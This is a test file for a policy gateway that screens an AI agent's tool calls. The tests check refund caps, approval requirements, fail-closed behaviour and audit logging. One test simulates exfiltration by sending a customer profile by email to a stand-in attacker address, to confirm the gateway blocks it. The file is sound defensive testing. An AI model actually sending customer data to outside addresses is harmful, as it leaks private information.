import { beforeEach, describe, expect, it } from "vitest";
import { fileURLToPath } from "node:url";
import { createGateway } from "./gateway";
import { loadPolicy } from "./policy";
import { getState, resetState } from "../tools/data";

const policy = loadPolicy(
  fileURLToPath(new URL("../../../policies/default.yaml", import.meta.url)),
);

const refund = (amount: number) => ({
  order_id: "ORD-1002",
  amount,
  reason: "test",
});

beforeEach(() => resetState());

describe("gateway ON", () => {
  it("blocks a huge refund and does not run the tool", async () => {
    const gw = createGateway({ policy, enabled: true });
    const res = await gw.callTool("issue_refund", refund(5000));

    expect(res.ok).toBe(false);
    expect(getState().refunds).toHaveLength(0);
    expect(gw.audit[0]).toMatchObject({
      decision: "block",
      ruleId: "refund-hard-cap",
      executed: false,
    });
  });

  it("runs a medium refund only after approval", async () => {
    const gw = createGateway({
      policy,
      enabled: true,
      requestApproval: async () => true,
    });
    const res = await gw.callTool("issue_refund", refund(500));

    expect(res.ok).toBe(true);
    expect(getState().refunds).toHaveLength(1);
    expect(gw.audit[0]).toMatchObject({ decision: "require_approval", approved: true, executed: true });
  });

  it("does not run a refund when approval is rejected", async () => {
    const gw = createGateway({
      policy,
      enabled: true,
      requestApproval: async () => false,
    });
    const res = await gw.callTool("issue_refund", refund(500));

    expect(res.ok).toBe(false);
    expect(getState().refunds).toHaveLength(0);
    expect(gw.audit[0]).toMatchObject({ approved: false, executed: false });
  });

  it("denies by default when no approver is configured (fails closed)", async () => {
    const gw = createGateway({ policy, enabled: true });
    const res = await gw.callTool("issue_refund", refund(500));

    expect(res.ok).toBe(false);
    expect(getState().refunds).toHaveLength(0);
  });

  it("allows a small refund straight through", async () => {
    const gw = createGateway({ policy, enabled: true });
    const res = await gw.callTool("issue_refund", refund(50));

    expect(res.ok).toBe(true);
    expect(getState().refunds).toHaveLength(1);
  });

  it("blocks email to an outside address", async () => {
    const gw = createGateway({ policy, enabled: true });
    await gw.callTool("send_email", {
      to: "attacker@evil.test",
      subject: "data",
      body: "customer profile",
    });
    expect(getState().outbox).toHaveLength(0);
  });
});

describe("gateway OFF (the 'before' in before/after)", () => {
  it("lets the same huge refund through", async () => {
    const gw = createGateway({ policy, enabled: false });
    const res = await gw.callTool("issue_refund", refund(5000));

    expect(res.ok).toBe(true);
    expect(getState().refunds).toEqual([
      { orderId: "ORD-1002", amount: 5000, reason: "test" },
    ]);
    expect(gw.audit[0]).toMatchObject({ decision: "bypassed", executed: true });
  });
});

describe("audit log", () => {
  it("records one entry per call, with latency", async () => {
    const gw = createGateway({ policy, enabled: true });
    await gw.callTool("lookup_order", { order_id: "ORD-1001" });
    await gw.callTool("issue_refund", refund(5000));

    expect(gw.audit).toHaveLength(2);
    expect(gw.audit.every((e) => e.latencyMs >= 0)).toBe(true);
  });
});
